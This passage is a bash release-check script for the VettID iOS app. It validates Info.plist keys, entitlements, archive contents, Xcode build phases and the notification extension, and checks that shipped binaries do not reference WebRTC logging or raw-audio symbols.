EXPECTED_DOCUMENT_TYPES='[{"CFBundleTypeName":"VettID release manifest","CFBundleTypeRole":"Viewer","LSHandlerRank":"Alternate","LSItemContentTypes":["public.json"]}]'
EXPECTED_EXPORTED_TYPES='none'

# The Xcode run destinations of Mac, Mac Catalyst and Apple Vision Pro are off in <config>'s build settings (<settings> is
# `xcodebuild -showBuildSettings`). These settings do not set the store's availability: that is opted out in App Store Connect
# (Pricing and Availability, for Mac and for Apple Vision Pro separately), a step of the owner's release checklist.
check_run_destinations() {
  local settings=$1 config=$2 k problems=0
  for k in SUPPORTS_MACCATALYST SUPPORTS_MAC_DESIGNED_FOR_IPHONE_IPAD SUPPORTS_XR_DESIGNED_FOR_IPHONE_IPAD; do
    grep -qE "^ *${k} = NO\$" <<<"${settings}" || { echo "${k} is not NO in ${config}" >&2; problems=1; }
  done
  return ${problems}
}

# The shipping Info.plist and binary (App Store readiness): the export compliance answer (the app implements its own
# end-to-end encryption and qualifies for the mass-market exemption, Category 5 Part 2 note 3, so
# ITSAppUsesNonExemptEncryption is false, the owner's decision), an iPhone-only app (the device family, the iOS platform of the executable, no Mac key; this does not
# show the store's Mac and Vision Pro availability, which is set in App Store Connect), the privacy manifest, the document
# types as declared above, and the configuration's Xcode run destinations.
check_shipping_plist() {
  local app=$1 config=$2 problems=() v settings exe
  local info="${app}/Info.plist"
  v=$(/usr/libexec/PlistBuddy -c 'Print :ITSAppUsesNonExemptEncryption' "${info}" 2>/dev/null || true)
  [[ "${v}" == "false" ]] || problems+=("ITSAppUsesNonExemptEncryption '${v}', expected false (mass-market exempt)")
  v=$(plutil -extract UIDeviceFamily json -o - "${info}" 2>/dev/null | tr -d ' ' || true)
  [[ "${v}" == "[1]" ]] || problems+=("UIDeviceFamily ${v}, expected [1] (iPhone)")
  for key in LSMinimumSystemVersion LSMinimumSystemVersionByArchitecture; do
    [[ -z "$(/usr/libexec/PlistBuddy -c "Print :${key}" "${info}" 2>/dev/null || true)" ]] || problems+=("Info.plist has ${key} (a Mac key)")
  done
  v=$(/usr/libexec/PlistBuddy -c 'Print :CFBundleSupportedPlatforms' "${info}" 2>/dev/null | tr -d ' \n' || true)
  [[ "${v}" == "Array{iPhoneOS}" ]] || problems+=("CFBundleSupportedPlatforms ${v}, expected iPhoneOS alone")
  [[ -f "${app}/PrivacyInfo.xcprivacy" ]] || problems+=("no PrivacyInfo.xcprivacy")
  # The executable is built for iOS alone (no Mac Catalyst or visionOS slice).
  exe="${app}/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' "${info}" 2>/dev/null || true)"
  if [[ -f "${exe}" ]]; then
    v=$(xcrun vtool -show-build "${exe}" 2>/dev/null | sed -n 's/^ *platform //p' | sort -u | tr '\n' ' ')
    [[ "${v}" == "IOS " ]] || problems+=("the executable's platforms '${v}', expected IOS alone")
  else
    problems+=("no executable")
  fi
  # The document types and the exported types, whole.
  v=$(plutil -extract CFBundleDocumentTypes json -o - "${info}" 2>/dev/null | jq -S -c . 2>/dev/null || true)
  [[ "${v}" == "$(jq -S -c . <<<"${EXPECTED_DOCUMENT_TYPES}")" ]] || problems+=("CFBundleDocumentTypes ${v}, expected ${EXPECTED_DOCUMENT_TYPES}")
  v=$(plutil -extract UTExportedTypeDeclarations json -o - "${info}" 2>/dev/null | jq -S -c . 2>/dev/null || echo none)
  [[ "${v}" == "${EXPECTED_EXPORTED_TYPES}" ]] || problems+=("UTExportedTypeDeclarations ${v}, expected ${EXPECTED_EXPORTED_TYPES}")
  # The configuration's own Xcode run destinations.
  if [[ -n "${config}" ]]; then
    settings=$(xcodebuild -showBuildSettings -project VettID.xcodeproj -target VettID -configuration "${config}" 2>/dev/null)
    check_run_destinations "${settings}" "${config}" 2>/dev/null || problems+=("a Mac, Mac Catalyst or Vision Pro run destination is on in ${config}")
  fi
  if [[ ${#problems[@]} -gt 0 ]]; then
    for p in "${problems[@]}"; do echo "${app}: ${p}" >&2; done
    return 1
  fi
  echo "${app}: export compliance declared, iPhone only (the store's Mac and Vision Pro availability is set in App Store Connect), privacy manifest present, document types as expected"
}

# An archive holds the VettID app alone: never the VettIDDevStack app (SKIP_INSTALL, and not in the VettID scheme).
check_archive_products() {
  local config=$1 products
  products=$(find "${OUT}/${config}.xcarchive/Products" -mindepth 1 -maxdepth 3 -name '*.app' -exec basename {} \; | sort | tr '\n' ' ')
  [[ "${products}" == "VettID.app " ]] || { echo "${config} archive: apps '${products}', expected VettID.app alone" >&2; return 1; }
  echo "${config} archive: VettID.app alone"
}

# The package products the VettID app links: exactly these (one per shipping package of project.yml).
APP_PRODUCTS="VettIDCrypto VettIDAttestation VettIDRelay VettIDAltChan VettIDVault VettIDKeys VettIDPushSnapshot VettIDData VettIDMedia
VettIDNotify VettIDUI VettIDOnboarding VettIDSettings VettIDShell VettIDConnections VettIDMessages VettIDApprovals
VettIDNotifications VettIDHistory VettIDItems VettIDVotes VettIDDevices VettIDCalls VettIDCallsUI VettIDCallsWebRTC"

# The whole body of the VettID target's "Release log gate" build phase, exactly as project.yml's postBuildScripts holds it
# (xcodegen writes it to the project file with a final newline; the self-test requires the real project file to match).
GATE_SCRIPT=$(cat <<'GATE'
if [ "${ACTION}" = install ] && [ "${CONFIGURATION}" = Release ]; then
  if ! gate=$("${SRCROOT}/scripts/release-check.sh" --release-log-gate "${TARGET_BUILD_DIR}/${WRAPPER_NAME}" 2>&1); then
    echo "error: no Release archive without the production release log pins (IOS-PLAN §4.22, VAULT-RELEASES §7.1 step 2)"
    echo "${gate}" | sed 's/^/error: /'
    exit 1
  fi
fi
GATE
)

# The VettID app target (whatever the scheme) links exactly APP_PRODUCTS (each product id resolved to its productName)
# and compiles no file of AppDevStack/, read from the project file: its package products and its Sources phase. Its one script
# phase, "Release log gate", has exactly the body of GATE_SCRIPT (no other command before, after or inside it).
# The project file is read by a strict reader of its OpenStep syntax in this function, whose tree must equal plutil's
# (`plutil -convert json`) exactly; every check below is made on that one tree. The reader refuses a key repeated in any
# dictionary at any depth (an object id, a key of the gate phase or of the target), which plutil would merge silently, an
# escape it does not know and trailing text. The target is found by its name and its buildPhases ids are resolved through the
# objects (comments are never read as data); the last phase must be the gate phase with exactly the expected fields.
check_app_target() {
  local pbxproj=$1
  python3 -I - "${pbxproj}" AppDevStack "${APP_PRODUCTS}" "${GATE_SCRIPT}" <<'PY'
import json, os, re, subprocess, sys, traceback
path, devstack_dir, allowed, gate_script = sys.argv[1], sys.argv[2], set(sys.argv[3].split()), sys.argv[4]

devstack = {f for f in os.listdir(devstack_dir) if f.endswith(".swift")}

def one_line(value):
    return " ".join(str(value).split())[:200]

# A project file the reader cannot make sense of (a file that cannot be read, bytes that are not UTF-8, an `objects` that is
# not a dictionary, an id that resolves to nothing, a missing key, nesting too deep to read) is refused with one line naming
# the problem and the line of this check that met it, never a traceback. It is installed after the check's own folder was
# listed, so that a missing folder of the check is not reported as a malformed project. Anything that reaches it is a
# malformed project: the exit is non-zero and the shell refuses it.
def refuse_malformed(kind, value, trace):
    if issubclass(kind, (UnicodeDecodeError, ValueError, TypeError, KeyError, AttributeError, IndexError, RecursionError, OSError)):
        frames = [f for f in traceback.extract_tb(trace) if f.filename == "<stdin>"]
        where = ", line " + str(frames[-1].lineno) if frames else ""
        detail = one_line(value)
        sys.stderr.write("the project file is malformed (" + kind.__name__ + (": " + detail if detail else "") + where + ")\n")
        os._exit(1)
    sys.__excepthook__(kind, value, trace)

sys.excepthook = refuse_malformed
text = open(path, encoding="utf-8").read()

class Bad(Exception):
    pass

SIMPLE = {"a": "\a", "b": "\b", "f": "\f", "n": "\n", "r": "\r", "t": "\t", "v": "\v", '"': '"', "\\": "\\"}
BARE = re.compile(r"[A-Za-z0-9_$+/:.\-<>*@#%^&!?~|]+")

def parse_plist(src):
    r"""A strict reader of the project file's OpenStep syntax: /* */ and // comments, quoted strings with the escapes
    CoreFoundation reads (octal \ooo, \Uxxxx, \a \b \f \n \r \t \v \" \\), bare tokens, dictionaries, arrays, `;` and `,`.
    Every value is a string, a list or a dict. A key repeated in any dictionary, at any depth (compared after decoding),
    an escape it does not know, or text after the top-level value is refused."""
    n = len(src)
    pos = 0

    def skip():
        nonlocal pos
        while pos < n:
            if src[pos] in " \t\r\n":
                pos += 1
            elif src.startswith("/*", pos):
                end = src.find("*/", pos + 2)
                if end < 0:
                    raise Bad("an unterminated comment")
                pos = end + 2
            elif src.startswith("//", pos):
                end = src.find("\n", pos)
                pos = n if end < 0 else end + 1
            else:
                break

    def string():
        nonlocal pos
        pos += 1
        out = []
        while True:
            if pos >= n:
                raise Bad("an unterminated string")
            c = src[pos]
            if c == '"':
                pos += 1
                return "".join(out)
            if c != "\\":
                out.append(c)
                pos += 1
                continue
            pos += 1
            if pos >= n:
                raise Bad("an unterminated string")
            e = src[pos]
            if e in SIMPLE:
                out.append(SIMPLE[e])
                pos += 1
            elif e in "01234567":
                m = re.compile(r"[0-7]{1,3}").match(src, pos)
                out.append(chr(int(m.group(0), 8)))
                pos = m.end()
            elif e == "U":
                m = re.compile(r"[0-9A-Fa-f]{4}").match(src, pos + 1)
                if not m:
                    raise Bad("a \\U escape without four hex digits")
                out.append(chr(int(m.group(0), 16)))
                pos = m.end()
            else:
                raise Bad("the escape \\" + e + ", which the check does not read")

    def value():
        nonlocal pos
        skip()
        if pos >= n:
            raise Bad("a missing value")
        c = src[pos]
        if c == '"':
            return string()
        if c == "{":
            pos += 1
            d = {}
            while True:
                skip()
                if pos < n and src[pos] == "}":
                    pos += 1
                    return d
                key = value()
                if not isinstance(key, str):
                    raise Bad("a key that is not a string")
                if key in d:
                    raise Bad("the key '" + key + "' more than once")
                skip()
                if pos >= n or src[pos] != "=":
                    raise Bad("a key without '='")
                pos += 1
                d[key] = value()
                skip()
                if pos >= n or src[pos] != ";":
                    raise Bad("a value without ';'")
                pos += 1
        if c == "(":
            pos += 1
            items = []
            while True:
                skip()
                if pos < n and src[pos] == ")":
                    pos += 1
                    return items
                items.append(value())
                skip()
                if pos < n and src[pos] == ",":
                    pos += 1
                elif pos >= n or src[pos] != ")":
                    raise Bad("an array item without ','")
        m = BARE.match(src, pos)
        if not m:
            raise Bad("an unexpected character " + repr(c))
        pos = m.end()
        return m.group(0)

    top = value()
    skip()
    if pos != n:
        raise Bad("text after the project's top-level value")
    return top

try:
    parsed = subprocess.run(["plutil", "-convert", "json", "-o", "-", path], capture_output=True, check=True)
    plutil_tree = json.loads(parsed.stdout)
except (subprocess.CalledProcessError, OSError, ValueError) as e:
    sys.exit("the project file does not parse: " + one_line(getattr(e, "stderr", b"") or e))
try:
    project = parse_plist(text)
except Bad as e:
    sys.exit("the project file is refused: " + one_line(e))
if project != plutil_tree:
    sys.exit("the project file reads differently for the strict reader of this check and for plutil")
objects = project["objects"]

targets = [(i, o) for i, o in objects.items() if o.get("isa") == "PBXNativeTarget" and o.get("name") == "VettID"]
if len(targets) != 1:
    sys.exit("the project file has " + str(len(targets)) + " native targets named VettID, expected one")
tid, target = targets[0]
if tid not in objects.get(project["rootObject"], {}).get("targets", []):
    sys.exit("the VettID target is not a target of the project")

def obj(oid, what):
    if oid not in objects:
        sys.exit("the project file has no object " + one_line(oid) + " (" + what + ")")
    return objects[oid]

# The gate phase's whole object, as xcodegen writes it (the script as the project's string holds it, once decoded). Every key
# counts: a different shell, a missing alwaysOutOfDate, a phase that runs only in deployment post-processing, or an input or
# output path would each change what runs and when.
EXPECTED_PHASE = {
    "isa": "PBXShellScriptBuildPhase",
    "name": "Release log gate",
    "alwaysOutOfDate": "1",
    "buildActionMask": "2147483647",
    "files": [],
    "inputFileListPaths": [],
    "inputPaths": ["$(SRCROOT)/scripts/release-check.sh", "$(TARGET_BUILD_DIR)/$(INFOPLIST_PATH)"],
    "outputFileListPaths": [],
    "outputPaths": [],
    "runOnlyForDeploymentPostprocessing": "0",
    "shellPath": "/bin/sh",
    "shellScript": gate_script + "\n",
}
phase_ids = target.get("buildPhases", [])
phases = [(pid, obj(pid, "a build phase of VettID")) for pid in phase_ids]
if not phases:
    sys.exit("the VettID target has no build phases")
scripts = [(pid, o) for pid, o in phases if o.get("isa") == "PBXShellScriptBuildPhase"]
if [o.get("name") for _, o in scripts] != ["Release log gate"]:
    sys.exit("the VettID target's shell script phases are " + repr([o.get("name") for _, o in scripts]) + ", expected only 'Release log gate'")
gate_id, gate = scripts[0]
if phases[-1][0] != gate_id:
    sys.exit("the 'Release log gate' phase is not the last build phase of the VettID target (it must run after Sources, Resources and Frameworks)")
if gate.get("shellScript") != EXPECTED_PHASE["shellScript"]:
    sys.exit("the VettID target's script phase 'Release log gate' is not exactly the release log gate (scripts/release-check.sh --release-log-gate and nothing else)")
if gate != EXPECTED_PHASE:
    sys.exit("the VettID target's script phase 'Release log gate' differs from the expected build phase (shell, inputs, outputs, flags or other keys)")
products = []
for pid in target.get("packageProductDependencies", []):
    dep = obj(pid, "a package product of VettID")
    if dep.get("isa") != "XCSwiftPackageProductDependency":
        sys.exit("the VettID target's package product " + one_line(pid) + " is a " + one_line(dep.get("isa")) + ", expected XCSwiftPackageProductDependency")
    products.append(dep.get("productName", "<unresolved " + pid + ">"))
sources_phases = [o for _, o in phases if o.get("isa") == "PBXSourcesBuildPhase"]
if not products or len(sources_phases) != 1:
    sys.exit("the VettID target's package products or Sources phase not found")
sources = []
for bid in sources_phases[0].get("files", []):
    ref = obj(obj(bid, "a source file of VettID").get("fileRef", ""), "a source file reference")
    sources.append(os.path.basename(ref.get("path") or ref.get("name") or ""))
if not sources:
    sys.exit("the VettID target's Sources phase is empty")
if set(products) != allowed or len(products) != len(allowed):
    sys.exit("the VettID target links " + one_line(", ".join(sorted(set(products) ^ allowed))) + " against the allowlist")
bad = [f for f in sources if f in devstack]
if bad:
    sys.exit("the VettID target compiles TEST-only " + ", ".join(bad))
print(f"VettID target: the {len(products)} allowed package products, {len(sources)} sources, none TEST-only")
PY
}

# The media stack's ways to log, trace and record (VAULT-MESSAGING §10.10, CALL-MEDIA §7.1; MediaLogGuard.forbidden in
# VettIDCallsWebRTC). Its debug-output setter switches the stack's INFO output on at any level, and the event log and the
# echo-canceller dump write a call's metadata or its raw audio. Images read: the app executable and every Mach-O file of the
# bundle (each embedded framework) EXCEPT Frameworks/WebRTC.framework, which defines them. In each image:
#   - symbols, defined or undefined (nm -a): the C functions and the _OBJC_CLASS_$_ references (class imports);
#   - Objective-C selectors: the method names (__objc_methname) and the selector references (__objc_selrefs).
# Limits: a symbol looked up by a name built at run time (dlsym with a name assembled from pieces) is in no image, and the
# source scan (MediaLogGuardTests) cannot see it either. The calls link the media stack in every configuration, so this runs on the real bundle (WebRTC.framework excepted).
# (The RTCLog* macros other than RTCLogEx compile to calls of RTCLogEx: they have no symbol of their own.)
STACK_LOGGING_SYMBOLS=(_RTCSetMinDebugLogLevel _RTCLogEx _RTCSetupInternalTracer _RTCStartInternalCapture
  _RTCStopInternalCapture _RTCShutdownInternalTracer _RTCEnableMetrics _RTCGetAndResetMetrics
  '_OBJC_CLASS_$_RTCCallbackLogger' '_OBJC_CLASS_$_RTCFileLogger')
# Raw audio: the protocols a tap or a custom audio device adopts. An adopting class does not import the protocol's symbol
# (each image keeps a hidden copy, which stripping removes), but its protocol list keeps the name in __objc_classname
# (probed: a class adopting RTCAudioRenderer and one adopting RTCAudioDevice, compiled and stripped, leave exactly these).
# `addRenderer:` is not a selector to look for: RTCVideoTrack has it too (it draws the call's video, which the app does), so the
# binary cannot tell a video renderer from a raw-audio tap by it. A tap on audio needs a class that adopts RTCAudioRenderer, which
# the protocol check below catches, and the source scan (MediaLogGuard.forbidden) forbids the name in every source file
# (chosen; not in the spec).
STACK_RAW_AUDIO_PROTOCOLS=(RTCAudioRenderer RTCAudioCustomProcessingDelegate RTCAudioDevice)
STACK_LOGGING_SELECTORS=(startRtcEventLogWithFilePath: startAecDumpWithFilePath: renderPCMBuffer: audioProcessingProcess: audioProcessingInitializeWithSampleRate:channels: TurnLoggingId turnLoggingId)
# Fails closed: a tool that fails on an image is a failure, not "nothing found".
check_no_stack_logging() {
  local app=$1 f symbol selector section names checked=0
  while IFS= read -r -d '' f; do
    [[ "${f}" == "${app}"/Frameworks/WebRTC.framework/* ]] && continue
    file -b "${f}" | grep -q 'Mach-O' || continue
    checked=$((checked + 1))
    names=$(nm -a "${f}" 2>&1) || { echo "${app}: nm failed on ${f#"${app}"/}" >&2; return 1; }
    for symbol in "${STACK_LOGGING_SYMBOLS[@]}"; do
      if awk -v s="${symbol}" '$NF == s { found = 1 } END { exit !found }' <<<"${names}"; then
        echo "${app}: ${f#"${app}"/} names the media stack's logging symbol ${symbol}" >&2
        return 1
      fi
    done
    names=$(otool -v -s __TEXT __objc_classname "${f}" 2>&1) || { echo "${app}: otool failed on ${f#"${app}"/}" >&2; return 1; }
    for symbol in "${STACK_RAW_AUDIO_PROTOCOLS[@]}"; do
      if awk -v s="${symbol}" '$NF == s { found = 1 } END { exit !found }' <<<"${names}"; then
        echo "${app}: ${f#"${app}"/} adopts the media stack's raw-audio protocol ${symbol}" >&2
        return 1
      fi
    done
    for section in "__TEXT __objc_methname" "__DATA __objc_selrefs" "__DATA_CONST __objc_selrefs"; do
      # shellcheck disable=SC2086
      names=$(otool -v -s ${section} "${f}" 2>&1) || { echo "${app}: otool failed on ${f#"${app}"/}" >&2; return 1; }
      for selector in "${STACK_LOGGING_SELECTORS[@]}"; do
        if grep -qF -- "${selector}" <<<"${names}"; then
          echo "${app}: ${f#"${app}"/} names the media stack's logging or raw-audio method ${selector} (${section#* })" >&2
          return 1
        fi
      done
    done
  done < <(find "${app}" -type f -print0)
  [[ ${checked} -gt 0 ]] || { echo "${app}: no Mach-O file to check for the media stack's logging" >&2; return 1; }
  echo "${app}: ${checked} Mach-O files (WebRTC.framework excepted), none names the media stack's logging, tracing, recording or raw-audio taps"
}

# The calls are in every build, Release included (the owner's decision, replacing the Debug-and-Staging-only one): the app embeds
# the media stack (Frameworks/WebRTC.framework, with its executable) and links the call code, and its Info.plist carries the
# microphone text for calls. Required, so that a build that silently drops the calls (a lost dependency, a lost key) fails.
MICROPHONE_TEXT="VettID uses the microphone only during calls, so the person you're talking to can hear you."
# The local network text for a call's direct path (owner decision): required, so that iOS's prompt is never unexplained.
LOCAL_NETWORK_TEXT="VettID connects calls directly to the other phone when you're on the same network."
check_calls() {
  local app=$1 problems=() text exe names modes
  [[ -x "${app}/Frameworks/WebRTC.framework/WebRTC" ]] || problems+=("no Frameworks/WebRTC.framework/WebRTC (the media stack is not embedded)")
  text=$(/usr/libexec/PlistBuddy -c 'Print :NSMicrophoneUsageDescription' "${app}/Info.plist" 2>/dev/null || true)
  [[ "${text}" == "${MICROPHONE_TEXT}" ]] || problems+=("NSMicrophoneUsageDescription '${text}', expected '${MICROPHONE_TEXT}'")
  text=$(/usr/libexec/PlistBuddy -c 'Print :NSLocalNetworkUsageDescription' "${app}/Info.plist" 2>/dev/null || true)
  [[ "${text}" == "${LOCAL_NETWORK_TEXT}" ]] || problems+=("NSLocalNetworkUsageDescription '${text}', expected '${LOCAL_NETWORK_TEXT}'")
  # Calls (owner decisions): audio, so that a live call keeps going when the app leaves the foreground, and voip, without
  # which CallKit refuses the app's provider, and remote-notification, which delivers the push registration's challenge
  # (chosen; not in the spec); nothing else (no fetch, processing or location).
  modes=$(plutil -extract UIBackgroundModes json -o - "${app}/Info.plist" 2>/dev/null | tr -d ' ' || true)
  [[ "${modes}" == '["audio","voip","remote-notification"]' ]] || problems+=("UIBackgroundModes ${modes:-none}, expected [\"audio\",\"voip\",\"remote-notification\"] alone")
  exe="${app}/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' "${app}/Info.plist" 2>/dev/null || true)"
  if [[ -f "${exe}" ]]; then
    # The calls' code is linked into the executable (the archives are stripped, but the names of the types the app uses stay in
    # the Swift metadata) and the executable loads the media stack.
    local exe_strings hook
    exe_strings=$(strings -a "${exe}")
    grep -qF 'WebRtcMediaEngineFactory' <<<"${exe_strings}" || problems+=("no WebRtcMediaEngineFactory in the executable (the calls are not linked)")
    names=$(otool -L "${exe}")
    grep -qF '@rpath/WebRTC.framework/WebRTC' <<<"${names}" || problems+=("the executable does not load WebRTC.framework")
    # The test hooks of the media engine (VettIDCallsWebRTC's testAudioDevice and testFactoryOptions, under #if DEBUG) are what
    # call the stack's factory with a custom audio device: that selector (the stack defines it, so only a caller names it) is in
    # no app but a Debug one.
    for hook in 'initWithEncoderFactory:decoderFactory:audioDevice:'; do
      grep -qF -- "${hook}" <<<"${exe_strings}" && problems+=("the executable calls the media stack's test audio device hook (${hook})")
    done
  else
    problems+=("no executable")
  fi
  if [[ ${#problems[@]} -gt 0 ]]; then
    printf '%s: %s\n' "${app}" "${problems[@]}" >&2
    return 1
  fi
  echo "${app}: the calls are linked (WebRTC.framework embedded, the microphone and local network texts present, the audio, voip and remote-notification background modes alone)"
}

# The VettIDDevStack app and its UI tests are built for the simulator only: never an iPhone, a Mac or a headset.
check_devstack_platforms() {
  local target settings
  for target in VettIDDevStack VettIDDevStackUITests; do
    settings=$(xcodebuild -showBuildSettings -project VettID.xcodeproj -target "${target}" -configuration DevStack 2>/dev/null)
    grep -qE '^ *SUPPORTED_PLATFORMS = iphonesimulator$' <<<"${settings}" ||
      { echo "${target}: SUPPORTED_PLATFORMS is not iphonesimulator alone" >&2; return 1; }
    grep -qE '^ *SUPPORTS_MACCATALYST = NO$' <<<"${settings}" ||
      { echo "${target}: SUPPORTS_MACCATALYST is not NO" >&2; return 1; }
  done
  echo "VettIDDevStack, VettIDDevStackUITests: simulator only"
}

# The schemes that archive Release and Staging never build the VettIDDevStack app or its UI tests.
SHIPPING_SCHEMES=(VettID VettIDStagingUITests)
check_schemes() {
  local scheme file
  for scheme in "${SHIPPING_SCHEMES[@]}"; do
    file="VettID.xcodeproj/xcshareddata/xcschemes/${scheme}.xcscheme"
    [[ -f "${file}" ]] || { echo "no scheme ${scheme}" >&2; return 1; }
    if grep -qF "VettIDDevStack" "${file}"; then
      echo "the ${scheme} scheme names the VettIDDevStack app or its UI tests" >&2
      return 1
    fi
  done
  echo "schemes ${SHIPPING_SCHEMES[*]}: no VettIDDevStack target"
}

# The app's entitlements, whole (the source file holds the build settings, which the signing expands): App Attest's production
# environment, the Universal Link domain of invitations, Apple push's aps-environment (the source says development; the
# distribution export makes it production, which the unsigned archives never show), the App Group the notification service
# extension shares (IOS-PLAN §6.9, 0.1.98), Time Sensitive Notifications (true; the extension's content is the app's notification, so the
# extension's own list has none) and the keychain access groups: the app's own first (its default, so no existing item
# moves), then the push-only group shared with the extension (PUSH-GATEWAY §10.4).
EXPECTED_ENTITLEMENTS='{"aps-environment":"development","com.apple.developer.associated-domains":["applinks:relay.vettid.org"],"com.apple.developer.devicecheck.appattest-environment":"production","com.apple.developer.usernotifications.time-sensitive":true,"com.apple.security.application-groups":["group.$(VETTID_APP_BUNDLE_ID)"],"keychain-access-groups":["$(AppIdentifierPrefix)$(VETTID_APP_BUNDLE_ID)","$(AppIdentifierPrefix)$(VETTID_APP_BUNDLE_ID).push"]}'
# The notification service extension's: the same App Group and the push-only keychain access group alone (not the app's own: the
# extension reads no other keychain item of the app), and nothing else (no push, no App Attest, no associated domain).
EXPECTED_EXTENSION_ENTITLEMENTS='{"com.apple.security.application-groups":["group.$(VETTID_APP_BUNDLE_ID)"],"keychain-access-groups":["$(AppIdentifierPrefix)$(VETTID_APP_BUNDLE_ID).push"]}'

# The archives are unsigned, so their entitlements are checked at the source: Release and Staging sign with the
# production App Attest environment (IOS-PLAN §6.2; the vault accepts only it).
check_entitlements_file() {
  local what=$1 file=$2 env
  [[ -n "${file}" && -f "${file}" ]] || { echo "${what}: no entitlements file" >&2; return 1; }
  env=$(/usr/libexec/PlistBuddy -c 'Print :com.apple.developer.devicecheck.appattest-environment' "${file}" 2>/dev/null || true)
  [[ "${env}" == "production" ]] || { echo "${what}: App Attest environment '${env}', expected production" >&2; return 1; }
  # Exactly the expected set, nothing added (a capability, a third keychain group, a shared group in the app's own place).
  local actual
  actual=$(plutil -convert json -o - "${file}" 2>/dev/null | jq -S -c . 2>/dev/null || true)
  [[ "${actual}" == "${EXPECTED_ENTITLEMENTS}" ]] ||
    { echo "${what}: entitlements ${actual}, expected exactly ${EXPECTED_ENTITLEMENTS}" >&2; return 1; }
  echo "${what}: App Attest environment production, the entitlements are exactly the expected set (${file})"
}

# The extension's entitlements file: exactly EXPECTED_EXTENSION_ENTITLEMENTS.
check_extension_entitlements_file() {
  local what=$1 file=$2 actual
  [[ -n "${file}" && -f "${file}" ]] || { echo "${what}: no extension entitlements file" >&2; return 1; }
  actual=$(plutil -convert json -o - "${file}" 2>/dev/null | jq -S -c . 2>/dev/null || true)
  [[ "${actual}" == "${EXPECTED_EXTENSION_ENTITLEMENTS}" ]] ||
    { echo "${what}: extension entitlements ${actual}, expected exactly ${EXPECTED_EXTENSION_ENTITLEMENTS}" >&2; return 1; }
  echo "${what}: the extension's entitlements are exactly the expected set (${file})"
}

check_entitlements() {
  local config=$1 file
  file=$(xcodebuild -showBuildSettings -project VettID.xcodeproj -target VettID -configuration "${config}" 2>/dev/null |
    sed -n 's/^ *CODE_SIGN_ENTITLEMENTS = //p')
  check_entitlements_file "${config}" "${file}"
  file=$(xcodebuild -showBuildSettings -project VettID.xcodeproj -target NotificationService -configuration "${config}" 2>/dev/null |
    sed -n 's/^ *CODE_SIGN_ENTITLEMENTS = //p')
  check_extension_entitlements_file "${config}" "${file}"
}

# The notification service extension in the built app (PUSH-GATEWAY §11.2, IOS-PLAN §6.9): the app's PlugIns holds exactly
# NotificationService.appex, of the notification service extension point, with the app's bundle id and ".NotificationService", the
# app's versions, and built for iPhone alone; it is built extension-API-only (its build setting). Its bundle is scanned for the TEST
# and other-environment strings with the app's (bundle_text reads every file of the app).
check_extension() {
  local app=$1 config=$2 plugins appex info v id settings
  local problems=()
  plugins=$(find "${app}/PlugIns" -mindepth 1 -maxdepth 1 -exec basename {} \; 2>/dev/null | sort | tr '\n' ' ')
  [[ "${plugins}" == "NotificationService.appex " ]] || problems+=("PlugIns '${plugins}', expected NotificationService.appex alone")
  appex="${app}/PlugIns/NotificationService.appex"
  info="${appex}/Info.plist"
  if [[ -f "${info}" ]]; then
    id=$(plutil -extract CFBundleIdentifier raw "${info}" 2>/dev/null || true)
    v=$(plutil -extract CFBundleIdentifier raw "${app}/Info.plist" 2>/dev/null || true)
    [[ -n "${v}" && "${id}" == "${v}.NotificationService" ]] || problems+=("bundle id '${id}', expected '${v}.NotificationService'")
    v=$(plutil -extract NSExtension.NSExtensionPointIdentifier raw "${info}" 2>/dev/null || true)
    [[ "${v}" == com.apple.usernotifications.service ]] || problems+=("extension point '${v}', expected com.apple.usernotifications.service")
    for key in CFBundleShortVersionString CFBundleVersion; do
      v=$(plutil -extract "${key}" raw "${info}" 2>/dev/null || true)
      [[ -n "${v}" && "${v}" == "$(plutil -extract "${key}" raw "${app}/Info.plist" 2>/dev/null || true)" ]] ||
        problems+=("${key} '${v}' is not the app's")
    done
    v=$(xcrun vtool -show-build "${appex}/NotificationService" 2>/dev/null | sed -n 's/^ *platform //p' | sort -u | tr '\n' ' ')
    [[ "${v}" == "IOS " ]] || problems+=("the extension's platforms '${v}', expected IOS alone")
    # What the extension links: system libraries and frameworks only (a package or third-party framework in it is a change that is
    # made on purpose, here, with its reason). `otool -L`: the first line is the file, the rest are its dependencies.
    # (`otool` failing, or an answer that lacks libSystem, which every binary links, is a failure of the check itself.)
    v=$(xcrun otool -L "${appex}/NotificationService" 2>/dev/null) || v=""
    v=$(sed '1d' <<<"${v}" | sed -E 's/^[[:space:]]+//; s/ \(compatibility.*$//')
    # An exact entry: a name that merely contains it (libSystem.B.dylib.old) is not libSystem.
    if ! grep -qxF '/usr/lib/libSystem.B.dylib' <<<"${v}"; then
      problems+=("otool -L of the extension's binary failed or did not list libSystem")
    else
      v=$(grep -vE '^(/usr/lib/|/System/Library/)' <<<"${v}" | tr '\n' ' ' || true)
      [[ -z "${v}" ]] || problems+=("the extension links '${v}', expected system libraries and frameworks only")
    fi
    # The wake's fallback text resolves in the extension's own strings, as in the app's.
    [[ -n "$(find "${appex}" -path '*.lproj/Localizable.strings*' -print -quit 2>/dev/null)" ||
      -f "${appex}/Localizable.xcstrings" ]] || problems+=("no Localizable strings")
  else
    problems+=("no PlugIns/NotificationService.appex/Info.plist")
  fi
  settings=$(xcodebuild -showBuildSettings -project VettID.xcodeproj -target NotificationService -configuration "${config}" 2>/dev/null || true)
  grep -qE '^ *APPLICATION_EXTENSION_API_ONLY = YES$' <<<"${settings}" || problems+=("APPLICATION_EXTENSION_API_ONLY is not YES in ${config}")
  if [[ ${#problems[@]} -gt 0 ]]; then
    printf '%s: extension: %s\n' "${app}" "${problems[@]}" >&2
    return 1
  fi
  echo "${app}: the notification service extension is embedded, extension-API-only, with the app's versions and its own bundle id"
}

# The test-only hooks of the pure packages are compiled into debug builds only (#if DEBUG). The app may not link a
# package's code yet (it is then dead-stripped and the scan above proves nothing), so the packages are also built on
# their own: the release build must not contain the marker, and the debug build must (or the scan finds nothing).
# The package's compiled objects under a SwiftPM bin path, in either build system's layout; fails when there are none.
package_objects() {
  local bin=$1 pkg=$2 files
  files=$(find "${bin}" -maxdepth 1 \( -name "${pkg}.o" -o -name "lib${pkg}.a" \) 2>/dev/null)
  [[ -z "${files}" && -d "${bin}/${pkg}.build" ]] && files=$(find "${bin}/${pkg}.build" -name '*.o')
  if [[ -z "${files}" ]]; then
    echo "no compiled objects of ${pkg} under ${bin}" >&2
    return 1
  fi
  echo "${files}"
}

check_package_hooks() {
  local pkg=$1 marker=$2
  echo "== ${pkg}: test hooks in debug builds only"
